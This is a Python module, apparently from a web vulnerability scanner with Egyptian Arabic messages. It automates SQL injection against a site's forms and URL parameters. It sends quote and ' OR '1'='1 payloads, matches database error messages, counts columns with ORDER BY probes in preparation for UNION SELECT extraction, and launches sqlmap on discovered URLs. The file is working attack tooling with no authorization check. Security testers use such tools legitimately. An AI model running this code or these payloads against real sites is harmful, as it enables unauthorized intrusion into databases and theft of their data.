# -*- coding: utf-8 -*-
import core as K
import re, urllib.parse

ERRS = ["you have an error in your sql syntax","warning: mysql","mysqli_","unclosed quotation mark",
        "sqlite3.operationalerror","sqlite error","pg_query","syntax error at or near","sqlstate",
        "pdoexception","unknown column","no such table","query failed","traceback (most recent call last)"]
PAYS = ["'", "\"", "' OR '1'='1"]

def _err(b):
    t = K.txt(b).lower()
    for e in ERRS:
        if e in t:
            return e
    return None

def _cols(url, key, form, breaker):
    for n in range(1, 8):
        pl = breaker + " ORDER BY %d-- " % n
        if form is not None:
            c, h, b, _ = K.submit(form, {key: pl})
        else:
            sp = urllib.parse.urlsplit(url)
            qs = urllib.parse.parse_qs(sp.query); qs[key] = [pl]
            u = urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode(qs, doseq=True), ""))
            c, h, b, _ = K.fetch(u)
        if c is None:
            return None
        if _err(b):
            return n - 1
    return None

def _scan(forms):
    K.head("حقن SQL")
    targets = []
    for f in forms:
        for n, t, v in f["fields"]:
            if t in ("submit","button","checkbox","radio","file","hidden"): continue
            targets.append(("form", f, n, v))
    for k, vals in K.PARAMS.items():
        for full, v in vals[:2]:
            targets.append(("param", full, k, v))
    done = set(); n = 0
    for kind, obj, key, val in targets:
        url0 = obj["action_full"] if kind == "form" else obj
        pk = (urllib.parse.urlsplit(url0).path, key)
        if pk in done: continue
        c0, h0, b0, _ = (K.submit(obj, {}) if kind == "form" else K.fetch(obj))
        base = K.txt(b0)
        got = None; breaker = None; url = url0
        for pl in PAYS:
            if kind == "form":
                c, h, b, _ = K.submit(obj, {key: (val or "1") + pl})
            else:
                sp = urllib.parse.urlsplit(obj)
                qs = urllib.parse.parse_qs(sp.query); qs[key] = [(val or "1") + pl]
                url = urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode(qs, doseq=True), ""))
                c, h, b, _ = K.fetch(url)
            if c is None: continue
            e = _err(b)
            if e and (e not in base.lower()):
                got = e; breaker = (val or "1") + pl; break
        if not got: continue
        K.say("  ✔ الحقن شغال على %s [%s]" % (url, key))
        K.say("    " + got)
        cols = _cols(url, key, obj if kind == "form" else None, breaker)
        extra = ""
        if cols and cols > 0:
            K.say("    عدد الأعمدة: %d" % cols)
            extra = " | UNION SELECT بـ %d عمود" % cols
        K.hit("حقن SQL في %s (خانة %s)" % (urllib.parse.urlsplit(url).path, key), "high", url, got + extra, "sqli")
        done.add(pk); n += 1
        if n >= 4: break
    return n

def _sqlmap():
    url = None
    for k, vals in K.PARAMS.items():
        if vals:
            url = vals[0][0]
            break
    if not url:
        K.miss("مفيش رابط فيه بارامتر لـ sqlmap")
        return
    K.head("sqlmap")
    K.typeln("sqlmap -u \"%s\" --batch ..." % url)
    out = K.run_tool(["sqlmap", "-u", url, "--batch", "--level", "1", "--risk", "1",
                      "--smart", "--timeout", "10", "--retries", "1", "--flush-session"],
                     timeout=600, maxlines=250)
    j = "\n".join(out)
    if re.search(r"is vulnerable|Parameter:\s*\S+\s*\(", j):
        m = re.search(r"Parameter:\s*\S+\s*\([^)]+\)", j)
        K.hit("sqlmap: حقن SQL مؤكد", "high", url, m.group(0) if m else "confirmed", "sqli")
    else:
        K.miss("sqlmap ملقاش")


def run():
    forms = K.FORMS or (K.crawl() and K.FORMS)
    _scan(forms)
    if K.have("sqlmap"):
        _sqlmap()
